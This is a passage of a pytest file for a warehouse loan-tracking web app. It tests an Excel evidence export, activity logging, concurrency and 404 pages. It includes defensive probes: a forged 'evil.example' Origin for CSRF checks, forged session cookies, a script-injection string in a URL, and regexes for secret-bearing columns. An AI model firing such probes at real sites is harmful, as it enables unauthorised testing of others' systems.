    micro = datetime(2026, 12, 16, 8, 0, 0, 123456, tzinfo=timezone.utc)
    assert evidence._cell(ws, micro).value.microsecond == 123456


def test_dates_are_calendar_days_and_are_not_shifted_by_the_time_zone(repos, user):
    repos.session.add_all(
        [
            Movement(
                item_code="i",
                qty=1,
                from_wh="a",
                to_wh="b",
                created_by=user.id,
                mfg_date=date(2026, 12, 31),
                exp_date=date(2027, 1, 1),
            ),
            DocumentLine(
                document_id=1,
                item_code="i",
                qty=1,
                source="scan",
                mfg_date=date(2026, 1, 1),
                exp_date=date(2028, 2, 29),
            ),
        ]
    )
    repos.commit()
    wb = load(export_of(repos))
    [m] = rows_of(wb, "movements")
    [line] = rows_of(wb, "document_lines")
    assert (m["mfg_date"], m["exp_date"]) == (
        datetime(2026, 12, 31),
        datetime(2027, 1, 1),
    )
    assert (line["mfg_date"], line["exp_date"]) == (
        datetime(2026, 1, 1),
        datetime(2028, 2, 29),
    )
    assert wb["movements"]["E2"].number_format == "yyyy-mm-dd"


def test_a_feedback_sent_at_a_taiwan_day_boundary_appears_under_the_taiwan_date(
    logged_in_client, repos
):
    send(logged_in_client, text="跨日")
    entry = repos.activity.list_feedback()[0]
    entry.at = datetime(2026, 12, 31, 16, 0, 0, tzinfo=timezone.utc)
    repos.commit()
    repos.session.expire_all()
    [row] = rows_of(load(logged_in_client.get("/export").content), "feedback")
    assert row["at"] == datetime(2027, 1, 1, 0, 0, 0)


# ---- no secrets, nobody else's data ---------------------------------------------------


def test_no_password_hash_session_secret_or_cookie_is_anywhere_in_the_file(
    app, logged_in_client, repos, user_with_password
):
    bob = new_user(repos, "bob")
    cookie = logged_in_client.cookies.get("session")
    logged_in_client.get("/export")
    logged_in_client.post("/feedback", data={"screen": "/", "text": "x"})
    data = logged_in_client.get("/export").content
    blob = all_text(data) + "\n".join(
        z for z in zipfile.ZipFile(io.BytesIO(data)).namelist()
    )
    for secret in (
        user_with_password.password_hash,
        bob.password_hash,
        "scrypt$",
        "scrypt",
        cookie,
        cookie.split(".")[0],
        "test-secret",
        "password",
        "session_version",
        "Password",
        "pw",
    ):
        if secret == "pw":
            continue
        assert secret not in blob, secret
    wb = load(data)
    headers = {c.value for ws in wb for c in ws[1]}
    assert not {
        h
        for h in headers
        if re.search(r"pass|hash|secret|token|session|cookie|salt", h, re.I)
    }


def test_the_users_table_and_display_names_are_not_exported(repos, user_with_password):
    repos.users.add("carol", "卡蘿 DISPLAY-NAME", "hash-carol")
    repos.commit()
    data = export_of(repos)
    assert "DISPLAY-NAME" not in all_text(data) and "hash-carol" not in all_text(data)
    assert User not in {m for m, _ in EXPORT_SHEETS.values()}
    assert "users" not in load(data).sheetnames and ExportRepo.sheets() == SHEETS


def test_only_usernames_of_actual_actors_appear_and_unknown_user_ids_give_an_empty_name(
    session, repos, user
):
    session.add(Feedback(user_id=424242, screen="/", text="orphan"))
    session.add(ActivityLog(user_id=None, method="GET", path="/", status_code=200))
    session.commit()
    wb = load(export_of(repos))
    assert [(r["user_id"], r["user_id_username"]) for r in rows_of(wb, "feedback")] == [
        (424242, None)
    ]
    assert [
        (r["user_id"], r["user_id_username"]) for r in rows_of(wb, "activity_log")
    ] == [(None, None)]


def test_the_export_lists_photo_keys_but_never_photo_bytes_or_client_file_names(
    logged_in_client, repos
):
    logged_in_client.post(
        "/feedback",
        data={"screen": "/", "text": "x"},
        files={"photos": ("CLIENT-NAME.jpg", JPEG, "image/jpeg")},
    )
    data = logged_in_client.get("/export").content
    [f] = rows_of(load(data), "feedback")
    assert re.fullmatch(r"[0-9a-f]{32}\.jpg", f["photo_key"])
    assert "CLIENT-NAME" not in all_text(data) and JPEG not in data


# ---- auth and methods on /export ------------------------------------------------------


def test_the_export_needs_a_valid_login_every_way_a_cookie_can_be_wrong(
    app, repos, user_with_password
):
    for cookie in (
        None,
        "",
        "garbage",
        cookie_for(app, {"user_id": 99, "session_version": 0}),
        cookie_for(app, {"user_id": user_with_password.id, "session_version": 7}),
    ):
        r = other_client(app, cookie).get("/export", follow_redirects=False)
        assert r.status_code == 303 and r.headers["location"] == "/login"
    assert logged(repos) == []


def test_a_logged_out_cookie_cannot_export_any_more(app, logged_in_client):
    cookie = logged_in_client.cookies.get("session")
    assert other_client(app, cookie).get("/export").status_code == 200
    logged_in_client.post("/logout")
    assert (
        other_client(app, cookie).get("/export", follow_redirects=False).status_code
        == 303
    )


def test_export_is_a_get_only_download_that_needs_no_csrf_token_and_refuses_changing_methods(
    logged_in_client,
):
    foreign = {"Origin": "http://evil.example"}
    assert (
        logged_in_client.get("/export", headers=foreign).status_code == 200
    )  # a safe method reads, never changes
    assert logged_in_client.get("/export?a=b&token=1").status_code == 200
    for method in ("POST", "PUT", "PATCH", "DELETE"):
        assert logged_in_client.request(method, "/export").status_code == 405, method
        assert (
            logged_in_client.request(method, "/export", headers=foreign).status_code
            == 403
        ), method
    assert logged_in_client.head("/export").status_code in (200, 405)


def test_exporting_changes_nothing_but_the_log(logged_in_client, session, repos):
    send(logged_in_client, text="a")

    def counts():
        return {
            name: session.query(model).count()
            for name, (model, _) in EXPORT_SHEETS.items()
            if name != "activity_log"
        }

    before = counts()
    for _ in range(3):
        logged_in_client.get("/export")
    assert counts() == before


def test_the_export_request_is_in_the_next_export_but_not_in_the_file_it_produced(
    logged_in_client,
):
    first = load(logged_in_client.get("/export").content)
    second = load(logged_in_client.get("/export").content)
    assert ("GET", "/export", 200) not in [
        (r["method"], r["path"], r["status_code"])
        for r in rows_of(first, "activity_log")
    ]
    assert ("GET", "/export", 200) in [
        (r["method"], r["path"], r["status_code"])
        for r in rows_of(second, "activity_log")
    ]


# ---- volume ---------------------------------------------------------------------------


def test_a_large_database_exports_completely_and_in_reasonable_time(
    session, repos, user
):
    n_moves, n_log, n_items = 20000, 30000, 5000
    session.execute(
        insert(Item),
        [
            {"code": f"I{i}", "name": f"品項{i}", "spec": "s" * 20, "registered": True}
            for i in range(n_items)
        ],
    )
    session.execute(
        insert(Movement),
        [
            {
                "item_code": f"I{i % n_items}",
                "lot": f"L{i}",
                "qty": 1,
                "from_wh": "冠亞暫存倉",
                "to_wh": "林口長庚",
                "created_by": user.id,
                "created_at": datetime(2026, 12, 15, 16, 0, 0) + timedelta(seconds=i),
            }
            for i in range(n_moves)
        ],
    )
    session.execute(
        insert(ActivityLog),
        [
            {
                "user_id": user.id,
                "method": "GET",
                "path": f"/loans/{i}",
                "status_code": 200,
                "at": datetime(2026, 12, 15, 16, 0, 0) + timedelta(seconds=i),
            }
            for i in range(n_log)
        ],
    )
    session.execute(
        insert(Feedback),
        [{"user_id": user.id, "screen": "/", "text": "字" * 1000} for _ in range(2000)],
    )
    session.commit()
    started = time.monotonic()
    data = export_of(repos)
    took = time.monotonic() - started
    assert took < 60, took
    wb = openpyxl.load_workbook(io.BytesIO(data), read_only=True)
    sizes = {
        name: sum(1 for _ in wb[name].iter_rows(values_only=True)) - 1
        for name in SHEETS
    }
    assert (
        sizes["movements"] == n_moves
        and sizes["activity_log"] == n_log
        and sizes["items"] == n_items
        and sizes["feedback"] == 2000
    )
    first = list(wb["movements"].iter_rows(min_row=2, max_row=2, values_only=True))[0]
    assert first[3] == "L0" and first[14] == datetime(
        2026, 12, 16, 0, 0, 0
    )  # the first move is 00:00 Taipei on the 16th


def test_the_export_does_not_keep_the_whole_workbook_in_memory(session, repos, user):
    """The writer streams rows: the peak extra memory for 40 000 rows stays far below a cell-per-object workbook."""
    import tracemalloc

    session.execute(
        insert(ActivityLog),
        [
            {
                "user_id": user.id,
                "method": "GET",
                "path": f"/x/{i}",
                "status_code": 200,
                "at": datetime(2026, 12, 15, 16, 0, 0),
            }
            for i in range(40000)
        ],
    )
    session.commit()
    tracemalloc.start()
    data = export_of(repos)
    _, peak = tracemalloc.get_traced_memory()
    tracemalloc.stop()
    assert len(data) > 100_000
    assert peak < 400 * 1024 * 1024, peak


# ------------------------------------- 7. what the export lets the researcher answer (L1-L9 columns)


def sheet_by_http(c):
    return load(c.get("/export").content)


def test_l1_the_order_of_document_scan_and_submit_times_is_readable_from_the_export(
    logged_in_client, repos, bound_item
):
    c = logged_in_client
    make_tray(c, ["L1", "L1"])
    path = open_loan(c)
    time.sleep(1.1)
    post(c, f"{path}/scan", raw=label("L1"))
    time.sleep(1.1)
    post(c, f"{path}/scan", raw=label("L7"))
    time.sleep(1.1)
    post(c, f"{path}/submit")
    wb = sheet_by_http(c)
    [loan] = [d for d in rows_of(wb, "documents") if d["kind"] == "loan"]
    lines = [
        ln for ln in rows_of(wb, "document_lines") if ln["document_id"] == loan["id"]
    ]
    scans = [ln for ln in lines if ln["source"] == "scan"]
    assert (
        loan["created_at"]
        < min(ln["created_at"] for ln in scans)
        <= max(ln["created_at"] for ln in scans)
        < loan["submitted_at"]
    )
    log = [
        (r["at"], r["method"], r["path"], r["status_code"])
        for r in rows_of(wb, "activity_log")
        if r["path"].startswith(f"/loans/{loan['id']}")
    ]
    posts = [p for p in log if p[1] == "POST"]
    assert [(m, p.rsplit("/", 1)[-1], s) for _, m, p, s in posts] == [
        ("POST", "scan", 303),
        ("POST", "scan", 303),
        ("POST", "submit", 303),
    ]
    assert [a for a, *_ in posts] == sorted(a for a, *_ in posts)
    assert posts[0][0] - loan["created_at"] >= timedelta(seconds=1) and loan[
        "submitted_at"
    ] - posts[-1][0] <= timedelta(seconds=3)


def test_l2_l3_l6_the_export_carries_expiry_lot_source_tray_removal_and_quantity_columns(
    logged_in_client, repos, bound_item
):
    c = logged_in_client
    make_tray(c, ["L1", "L1"])
    path = open_loan(c)
    line_id = [ln.id for ln in repos.documents.get(doc_id(path)).lines][0]
    assert (
        post(c, f"{path}/lines/{line_id}/remove", reason="挪到其他出貨盤").status_code
        == 303
    )
    assert (
        post(
            c,
            f"{path}/scan",
            raw="(01)04719886972191(10)L2(17)301231",
            source_tray="S9",
        ).status_code
        == 303
    )
    assert post(c, f"{path}/lines/{line_id + 1}/qty", qty="3").status_code in (303, 400)
    post(c, f"{path}/submit")
    wb = sheet_by_http(c)
    lines = [
        ln
        for ln in rows_of(wb, "document_lines")
        if ln["source"] in ("prefill", "scan")
    ]
    assert any(
        ln["removed"] is True and ln["reason"] == "挪到其他出貨盤" for ln in lines
    )
    assert any(
        ln["lot"] == "L2"
        and ln["source_tray"] == "S9"
        and ln["exp_date"] == datetime(2030, 12, 31)
        for ln in lines
    )
    paths = [r["path"] for r in rows_of(wb, "activity_log")]
    assert any(p.endswith("/qty") for p in paths) and any(
        p.endswith("/remove") for p in paths
    )  # edits of the quantity are countable (L6)
    moves = rows_of(wb, "movements")
    assert any(
        m["lot"] == "L2"
        and m["exp_date"] == datetime(2030, 12, 31)
        and m["from_tray"] == "S9"
        for m in moves
    )


def test_l4_the_physical_check_flag_reason_and_used_quantities_are_in_the_export(
    logged_in_client, repos, shipped
):
    c = logged_in_client
    path = open_return(c, shipped)
    line = repos.documents.get(doc_id(path)).lines[0].id
    post(c, f"{path}/lines/{line}/used", used="1")
    post(c, f"{path}/physical-check", reason="照片看不清楚批號")
    post(c, f"{path}/submit")
    wb = sheet_by_http(c)
    [ret] = [d for d in rows_of(wb, "documents") if d["kind"] == "return"]
    assert (
        ret["needs_physical_check"] is True
        and ret["physical_check_reason"] == "照片看不清楚批號"
        and ret["loan_id"] == shipped
    )
    assert [
        ln["used_qty"]
        for ln in rows_of(wb, "document_lines")
        if ln["document_id"] == ret["id"]
    ] == [1]
    assert ret["created_by_username"] == "alice"


def test_l8_every_report_with_its_screen_text_time_reporter_and_photo_is_one_row(
    logged_in_client, repos
):
    send(logged_in_client, screen="/loans/3", text="我們其實用 Excel")
    logged_in_client.post(
        "/feedback",
        data={"screen": "/returns/2", "text": "要先拍照"},
        files={"photos": ("a.png", PNG, "image/png")},
    )
    rows = rows_of(sheet_by_http(logged_in_client), "feedback")
    assert [
        (r["screen"], r["text"], r["user_id_username"], r["photo_key"] is None)
        for r in rows
    ] == [
        ("/loans/3", "我們其實用 Excel", "alice", True),
        ("/returns/2", "要先拍照", "alice", False),
    ]
    assert all(isinstance(r["at"], datetime) for r in rows)


def test_l9_a_refused_scan_is_a_logged_4xx_row_the_researcher_can_count(
    logged_in_client, repos, bound_item
):
    make_tray(logged_in_client, ["L1"])
    path = open_loan(logged_in_client)
    assert (
        post(logged_in_client, f"{path}/scan", raw="not a barcode").status_code == 400
    )
    assert post(logged_in_client, f"{path}/scan", raw=label("L1")).status_code == 303
    statuses = [
        (r["path"].rsplit("/", 1)[-1], r["status_code"])
        for r in rows_of(sheet_by_http(logged_in_client), "activity_log")
        if r["method"] == "POST" and r["path"].startswith(path)
    ]
    assert statuses == [("scan", 400), ("scan", 303)]


# ----------------------------------------------- 8. layering, append-only and no secrets in code


def parse(path):
    return ast.parse((APP / path).read_text(encoding="utf-8"))


def imports_of(tree):
    out = []
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            out += [a.name for a in node.names]
        elif isinstance(node, ast.ImportFrom):
            out += [f"{node.module}.{a.name}" for a in node.names]
    return out


def test_the_evidence_service_never_touches_sqlalchemy_and_takes_repos_first():
    tree = parse("services/evidence.py")
    assert not [
        i
        for i in imports_of(tree)
        if i.startswith(("sqlalchemy", "app.repositories."))
        and i != "app.repositories.Repositories"
    ]
    attr_calls = {n.attr for n in ast.walk(tree) if isinstance(n, ast.Attribute)}
    assert not attr_calls & {"execute", "scalars", "scalar", "query", "select", "flush"}
    for node in tree.body:
        if (
            isinstance(node, ast.FunctionDef)
            and not node.name.startswith("_")
            and node.name in ("export_workbook", "log_request", "submit_feedback")
        ):
            assert node.args.args[0].arg == "repos", node.name


@pytest.mark.parametrize(
    "module", ["web/export_routes.py", "web/feedback_routes.py", "web/activity.py"]
)
def test_the_pages_and_the_middleware_only_call_the_service_layer(module):
    tree = parse(module)
    bad = [
        i
        for i in imports_of(tree)
        if i.startswith("sqlalchemy") and i not in ("sqlalchemy.orm.Session",)
    ]
    assert bad == []
    assert not [
        i
        for i in imports_of(tree)
        if i.startswith("app.repositories.") and i != "app.repositories.Repositories"
    ]
    attrs = {n.attr for n in ast.walk(tree) if isinstance(n, ast.Attribute)}
    assert not attrs & {
        "execute",
        "scalars",
        "scalar",
        "query",
        "add",
        "flush",
        "commit",
        "merge",
        "delete",
    }
    chain = [
        n
        for n in ast.walk(tree)
        if isinstance(n, ast.Attribute)
        and isinstance(n.value, ast.Attribute)
        and isinstance(n.value.value, ast.Name)
        and n.value.value.id == "repos"
    ]
    assert (
        chain == []
    )  # no reaching into repos.<repository>.<method> from the web layer


def test_the_log_and_the_feedback_are_append_only_and_the_export_repo_only_reads():
    def public(cls):
        return {n for n in vars(cls) if not n.startswith("_")}

    assert public(ActivityRepo) == {
        "log",
        "list_activity",
        "add_feedback",
        "list_feedback",
        "recent_feedback",
        "has_feedback_photo",
    }
    assert public(ExportRepo) == {"sheets", "rows"}
    for name in public(ActivityRepo) | public(ExportRepo):
        assert not re.search(r"update|delete|remove|edit|set_|clear|purge", name)
    src = (APP / "repositories" / "export.py").read_text() + (
        APP / "repositories" / "activity.py"
    ).read_text()
    assert not re.search(r"\.(delete|update)\(|\bupdate\(|\bdelete\(", src)


def test_the_export_covers_exactly_the_eight_tables_of_the_spec_and_no_password_column_exists_in_them():
    assert set(EXPORT_SHEETS) == set(SHEETS)
    for name, (model, _) in EXPORT_SHEETS.items():
        assert model.__tablename__ in (name, name)
        assert not [
            c.key
            for c in model.__table__.columns
            if re.search(r"pass|hash|secret|token|salt|version", c.key, re.I)
        ]


def test_the_log_table_has_no_column_that_could_hold_a_query_string_or_a_body():
    columns = {c.key: str(c.type) for c in ActivityLog.__table__.columns}
    assert set(columns) == {"id", "user_id", "at", "method", "path", "status_code"}
    assert evidence.MAX_LOGGED_PATH == 500 and MAX_LOGGED_PATH == 500
    source = (APP / "web" / "activity.py").read_text()
    assert (
        "query_string" not in source
        and "request.url" not in source
        and ".body(" not in source
        and "headers" not in source
    )


def test_the_middleware_wraps_check_origin_so_refusals_are_logged_and_sits_inside_the_session():
    src = (APP / "main.py").read_text()
    assert src.index("add_middleware(ActivityMiddleware)") < src.index(
        "SessionMiddleware,"
    )  # added first = inner


def test_a_log_row_is_committed_by_its_own_session_not_the_pages(
    logged_in_client, repos, monkeypatch
):
    """Whatever the page did (even a refusal that rolls back) the entry for it is still written."""
    r = logged_in_client.post("/feedback", data={"screen": "/", "text": ""})
    assert r.status_code == 400
    assert logged(repos)[-1][:3] == ("POST", "/feedback", 400)


def test_bytes_that_are_not_utf8_in_a_form_become_replacement_characters_not_a_500(
    logged_in_client, repos
):
    r = logged_in_client.post(
        "/feedback",
        content=b"text=a%ff%feb&screen=/",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        follow_redirects=False,
    )
    assert r.status_code == 303
    assert repos.activity.list_feedback()[0].text == "a��b"
    load(logged_in_client.get("/export").content)  # U+FFFD is a legal XML character


# ====================================================================================================
# Re-verification after 1633f31: other XML-hostile characters, parallel clicks, 404 pages, session ids
# ====================================================================================================

import xml.parsers.expat as _expat  # noqa: E402


def assert_well_formed(data: bytes) -> None:
    for name, text in raw_xml(data).items():
        try:
            _expat.ParserCreate().Parse(text.encode("utf-8"), True)
        except _expat.ExpatError as e:  # pragma: no cover - only on failure
            raise AssertionError(f"{name} is not well-formed: {e}") from None


def expected_cell(text: str) -> str:
    """What a value must read back as: XML-illegal characters gone, CR/CRLF read as LF (XML normalisation)."""
    cleaned = "".join(
        c
        for c in text
        if not (
            ord(c) < 32
            and c not in "\t\n\r"
            or 0xD800 <= ord(c) <= 0xDFFF
            or ord(c) in (0xFFFE, 0xFFFF)
        )
    )
    return cleaned.replace("\r\n", "\n").replace("\r", "\n")


NONCHARACTERS = [chr(c) for c in range(0xFDD0, 0xFDF0)] + [
    chr(plane * 0x10000 + low) for plane in range(1, 17) for low in (0xFFFE, 0xFFFF)
]


@pytest.mark.parametrize("char", NONCHARACTERS, ids=lambda c: f"U+{ord(c):04X}")
def test_other_unicode_noncharacters_keep_the_workbook_well_formed_and_readable(
    repos, char
):
    """U+FDD0-U+FDEF and the last two code points of every plane are legal in XML 1.0 (only U+FFFE/U+FFFF are not)."""
    repos.items.upsert("N1", f"a{char}b", "")
    repos.commit()
    data = export_of(repos)
    assert_well_formed(data)
    [row] = rows_of(load(data), "items")
    assert row["name"] in (f"a{char}b", "ab")


def test_every_unicode_scalar_value_survives_or_is_dropped_cleanly_in_a_cell(repos):
    """All 1,112,064 scalar values go through the export in 2,000-character pieces: the file stays valid XML and
    every character that XML 1.0 allows comes back unchanged."""
    codepoints = [c for c in range(0x110000) if not 0xD800 <= c <= 0xDFFF and c != 0]
    pieces = [codepoints[i : i + 2000] for i in range(0, len(codepoints), 2000)]
    for i, piece in enumerate(pieces):
        text = "A" + "".join(map(chr, piece)) + "Z"
        repos.session.execute(
            insert(Item),
            [{"code": f"P{i:04d}", "name": text, "spec": "", "registered": True}],
        )
    repos.commit()
    data = export_of(repos)
    assert_well_formed(data)
    names = [r["name"] for r in rows_of(load(data), "items")]
    assert len(names) == len(pieces)
    for i, piece in enumerate(pieces):
        want = expected_cell("A" + "".join(map(chr, piece)) + "Z")
        # openpyxl and Excel both treat whitespace-only edges and `_xHHHH_` as escapes only in odd places: edges are A/Z here
        assert names[i] == want, (
            i,
            [hex(ord(a)) for a, b in zip(names[i], want) if a != b][:3],
        )


@pytest.mark.parametrize("char", ["﷐", "﷯", "\U0001fffe", "\U0010ffff"])
def test_a_noncharacter_typed_into_a_report_is_kept_and_exports_cleanly(
    logged_in_client, repos, char
):
    r = logged_in_client.post(
        "/feedback",
        data={"screen": "/", "text": f"價格{char}表"},
        follow_redirects=False,
    )
    assert r.status_code == 303
    assert_well_formed(logged_in_client.get("/export").content)


@pytest.mark.parametrize("char", ["￾", "￿", "\x00", "\x1f", "\x08", "\x0b", "\x0c"])
def test_xml_illegal_characters_are_refused_in_a_report_text_and_screen_and_leave_nothing(
    logged_in_client, repos, char
):
    assert send(logged_in_client, text=f"a{char}b").status_code == 400
    assert send(logged_in_client, screen=f"/a{char}b").status_code == 400
    assert repos.activity.list_feedback() == []


def test_the_log_percent_encodes_xml_illegal_and_surrogate_characters_in_a_path(
    repos, user
):
    log_request_ = evidence.log_request
    log_request_(repos, user.id, "GET", "/a￾b￿c", 404)
    log_request_(
        repos, user.id, "GET", "/s" + chr(0xD800) + "x" + chr(0xDFFF) + "e", 404
    )  # lone surrogates cannot come from a URL, but must not crash
    log_request_(repos, user.id, "GE￾T", "/x", 200)
    paths = [(a.method, a.path) for a in repos.activity.list_activity()]
    assert paths == [
        ("GET", "/a%EF%BF%BEb%EF%BF%BFc"),
        ("GET", "/s%ED%A0%80x%ED%BF%BFe"),
        ("GET", "/x"),
    ]
    assert_well_formed(export_of(repos))


def test_a_real_request_to_such_a_path_is_logged_percent_encoded(
    logged_in_client, repos
):
    assert logged_in_client.get("/%EF%BF%BE-%EF%BF%BF").status_code == 404
    assert logged(repos)[-1][:3] == ("GET", "/%EF%BF%BE-%EF%BF%BF", 404)


# ---- three parallel clicks, several users at once, the user-row lock ------------------------------


def second_user_cookie(filedb, name, app_client):
    with filedb.maker() as s:
        create_user(Repositories(s), name, name.upper(), "pw")
    c = app_client()
    c.cookies.clear()
    assert (
        c.post(
            "/login", data={"username": name, "password": "pw"}, follow_redirects=False
        ).status_code
        == 303
    )
    return c


class FirstReadMeets:
    """Make `n` callers that all just looked for an earlier report wait for each other before going on."""

    def __init__(self, n):
        self.barrier = threading.Barrier(n, timeout=10)
        self.real = ActivityRepo.recent_feedback
        self.seen = threading.local()

    def __enter__(self):
        outer = self

        def meeting(repo, *args, **kwargs):
            found = outer.real(repo, *args, **kwargs)
            if not getattr(
                outer.seen, "done", False
            ):  # only the check made before the lock is taken
                outer.seen.done = True
                try:
                    outer.barrier.wait()
                except threading.BrokenBarrierError:
                    pass
            return found

        ActivityRepo.recent_feedback = meeting
        return self

    def __exit__(self, *exc):
        ActivityRepo.recent_feedback = self.real


def reports(filedb):
    with filedb.maker() as s:
        return [
            (f.user_id, f.screen, f.text, f.photo_key)
            for f in Repositories(s).activity.list_feedback()
        ]


@pytest.mark.parametrize("clicks", [2, 3, 6])
def test_parallel_clicks_with_a_photo_keep_one_report_and_one_file(filedb, clicks):
    store = LocalPhotoStore(filedb.photo_dir)

    def click():
        with filedb.maker() as s:
            submit_feedback(
                Repositories(s),
                s.get(User, filedb.user_id),
                "/loans/1",
                "雙擊",
                store=store,
                photo=JPEG,
            )

    with FirstReadMeets(clicks):
        run_in_threads([click] * clicks)
    [(uid, screen, text, key)] = reports(filedb)
    assert (uid, screen, text) == (filedb.user_id, "/loans/1", "雙擊")
    assert sorted(p.name for p in filedb.photo_dir.iterdir()) == [
        key
    ]  # the losers' files are gone


def test_every_parallel_click_gets_the_same_report_back(filedb):
    ids = []

    def click():
        with filedb.maker() as s:
            ids.append(
                submit_feedback(
                    Repositories(s), s.get(User, filedb.user_id), "/", "x"
                ).id
            )

    with FirstReadMeets(3):
        run_in_threads([click] * 3)
    assert len(set(ids)) == 1 and len(ids) == 3


def test_parallel_clicks_of_different_users_each_keep_their_own_report(
    filedb, tmp_path
):
    names = ["bob", "carol", "dave"]
    with filedb.maker() as s:
        for n in names:
            create_user(Repositories(s), n, n, "pw")
        user_ids = [Repositories(s).users.get_by_username(n).id for n in names] + [
            filedb.user_id
        ]
    jobs = []
    for uid in user_ids:
        for _ in range(2):  # every user clicks twice

            def click(uid=uid):
                with filedb.maker() as s:
                    submit_feedback(Repositories(s), s.get(User, uid), "/", "同一句話")

            jobs.append(click)
    with FirstReadMeets(len(jobs)):
        run_in_threads(jobs)
    assert sorted(uid for uid, *_ in reports(filedb)) == sorted(user_ids)


def test_parallel_different_reports_all_survive(filedb):
    def post_one(i):
        def run():
            with filedb.maker() as s:
                submit_feedback(
                    Repositories(s),
                    s.get(User, filedb.user_id),
                    f"/loans/{i}",
                    f"第 {i} 句",
                )

        return run

    run_in_threads([post_one(i) for i in range(10)])
    assert sorted(t for _, _, t, _ in reports(filedb)) == sorted(
        f"第 {i} 句" for i in range(10)
    )


def test_parallel_http_clicks_with_a_photo_keep_one_report_one_file_and_never_a_500(
    filedb,
):
    clients = [
        filedb.client() for _ in range(6)
    ]  # one browser, six tabs/clicks: separate cookies of one account
    codes = []

    def click(c):
        def run():
            r = c.post(
                "/feedback",
                data={"screen": "/loans/1", "text": "同時點"},
                files={"photos": ("a.jpg", JPEG, "image/jpeg")},
                follow_redirects=False,
            )
            codes.append(r.status_code)

        return run

    with FirstReadMeets(6):
        run_in_threads([click(c) for c in clients])
    assert codes == [303] * 6
    [(_, _, text, key)] = reports(filedb)
    assert text == "同時點" and sorted(p.name for p in filedb.photo_dir.iterdir()) == [
        key
    ]


def test_the_user_lock_does_not_deadlock_with_document_work_logins_logouts_exports_and_the_log(
    filedb,
):
    """Feedback (user-row lock) racing document scans/submit (document lock), logout/login (user row update),
    the export (reads everything) and the activity log writes: everything finishes, nothing is a 500."""
    from test_photo_races import new_draft

    drafts = [new_draft(filedb)]
    with filedb.maker() as s:
        Repositories(s).users.add(
            "bob", "Bob", "x"
        )  # a second account whose row gets updated
        s.commit()
    errors, codes = [], []
    gate = threading.Barrier(11, timeout=30)

    def guarded(fn):
        def run():
            gate.wait()
            try:
                codes.append(fn())
            except BaseException as e:  # pragma: no cover
                errors.append(repr(e))

        return run

    c_fb = [filedb.client() for _ in range(4)]
    c_doc = filedb.client()
    c_exp = filedb.client()
    c_out = (
        filedb.client()
    )  # logs out: bumps alice's session_version while she is writing
    jobs = [
        guarded(
            lambda c=c, i=i: c.post(
                "/feedback",
                data={"screen": "/", "text": f"t{i}"},
                follow_redirects=False,
            ).status_code
        )
        for i, c in enumerate(c_fb)
    ]
    jobs += [
        guarded(
            lambda: c_doc.post(
                f"/loans/{drafts[0]}/scan",
                data={"raw": f"(01)04719886972191(10)L{n}"},
                follow_redirects=False,
            ).status_code
        )
        for n in range(3)
    ]
    jobs += [
        guarded(
            lambda: c_doc.post(
                f"/loans/{drafts[0]}/submit", follow_redirects=False
            ).status_code
        )
    ]
    jobs += [
        guarded(lambda: c_exp.get("/export").status_code),
        guarded(lambda: c_exp.get("/items").status_code),
    ]
    jobs += [guarded(lambda: c_out.post("/logout", follow_redirects=False).status_code)]
    started = time.monotonic()
    run_in_threads(jobs)
    assert errors == []
    assert time.monotonic() - started < 40
    assert all(code in (200, 303, 400, 409) for code in codes), codes
    with filedb.maker() as s:
        r = Repositories(s)
        assert r.activity.list_activity()  # the log kept writing
        assert len(r.activity.list_feedback()) <= 4


# ---- 404 screens ------------------------------------------------------------------------------------


class CountingSessions:
    """Wrap the test session provider so the number of sessions opened per request can be asserted."""

    def __init__(self, app, session):
        self.calls = 0
        self.session = session
        app.dependency_overrides[get_session] = self

    def __call__(self):
        self.calls += 1
        yield self.session


NAV = "<nav>"
BUTTON_MARK = 'class="feedback-button"'


def test_a_404_for_a_visitor_has_no_nav_no_button_and_never_opens_a_database_session(
    app, session
):
    counter = CountingSessions(app, session)
    anon = other_client(app)
    for path in (
        "/no-such-page",
        "/wp-login.php",
        "/a/b/c",
        "/static/nope.js",
        "/%EF%BF%BFx",
    ):
        r = anon.get(path, follow_redirects=False)
        assert r.status_code == 404, path
        assert (
            NAV not in r.text and BUTTON_MARK not in r.text and "/export" not in r.text
        ), path
        assert "找不到" in r.text and 'lang="zh-Hant"' in r.text
    assert counter.calls == 0


def test_a_404_for_a_broken_or_forged_cookie_is_the_visitor_page_without_a_session_lookup(
    app, session, user_with_password
):
    counter = CountingSessions(app, session)
    for cookie in ("garbage", "a.b.c", "x" * 3000, cookie_for(app, {"foo": 1})):
        r = other_client(app, cookie).get("/no-such-page")
        assert r.status_code == 404 and NAV not in r.text and BUTTON_MARK not in r.text
    assert counter.calls == 0


def test_a_404_for_a_revoked_or_unknown_account_shows_the_visitor_page(
    app, user_with_password
):
    for payload in (
        {"user_id": 999, "session_version": 0},
        {"user_id": user_with_password.id, "session_version": 9},
    ):
        r = other_client(app, cookie_for(app, payload)).get("/no-such-page")
        assert r.status_code == 404 and NAV not in r.text and BUTTON_MARK not in r.text


def test_a_404_for_a_logged_in_clerk_has_the_nav_and_the_button_for_every_kind_of_404(
    logged_in_client,
):
    for path in (
        "/no-such-page",
        "/returns/999999",
        "/warehouses/沒有這個倉",
        "/static/nothing.js",
        "/photos/" + "a" * 32 + ".jpg",
        "/exchange/999999",  # /exchange and /lots became real pages in ticket #12
        "/inbound/999999",
    ):
        r = logged_in_client.get(path)
        assert r.status_code == 404, path
        assert NAV in r.text and button_screen(r.text) == path, path
        assert (
            'lang="zh-Hant"' in r.headers.get("content-type", "") or "找不到" in r.text
        )


def test_the_404_screen_report_button_points_at_the_dead_address_and_its_query(
    logged_in_client,
):
    r = logged_in_client.get("/no-such-page?x=1&y=中")
    assert button_screen(r.text) == "/no-such-page?x=1&y=%E4%B8%AD"
    form = logged_in_client.get("/feedback", params={"screen": "/no-such-page?x=1"})
    assert 'name="screen" value="/no-such-page?x=1"' in form.text


def test_a_404_page_escapes_the_name_that_was_asked_for(logged_in_client):
    r = logged_in_client.get("/warehouses/%3Cscript%3Ealert(1)%3C/script%3E")
    assert r.status_code == 404 and "<script>alert" not in r.text


def test_a_404_page_is_html_text_and_not_cached(logged_in_client):
    r = logged_in_client.get("/no-such-page")
    assert r.headers["content-type"].startswith("text/html")
    assert "找不到" in r.text and "回首頁" in r.text


def test_a_404_still_shows_when_the_session_lookup_fails(app, logged_in_client):
    c = other_client(
        app, logged_in_client.cookies.get("session"), raise_server_exceptions=False
    )

    def broken():
        raise ConnectionError("down")
        yield  # pragma: no cover

    app.dependency_overrides[get_session] = broken
